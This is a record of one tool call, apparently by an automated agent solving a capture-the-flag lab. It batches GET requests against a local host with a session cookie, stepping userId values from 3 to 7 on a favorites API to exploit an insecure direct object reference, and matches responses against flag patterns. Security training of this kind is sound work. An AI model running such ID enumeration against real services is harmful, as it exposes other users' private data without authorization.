# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, enumerate all user favorites looking for flag in restaurant data","directly_call_identifier":"idor_enum_userid_3_to_12","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32855","concurrent":5,"headers":"Cookie: PHPSESSID=c99fu2pk5c1h8mn81n3urn0q6g","method":"GET","paths":"api/get_favorite_restaurants.php?userId=3\napi/get_favorite_restaurants.php?userId=4\napi/get_favorite_restaurants.php?userId=5\napi/get_favorite_restaurants.php?userId=6\napi/get_favorite_restaurants.php?userId=7","regexp-match":"flag\\{|FLAG\\{|CTF\\{|flag_\\{","timeout":10}}
```

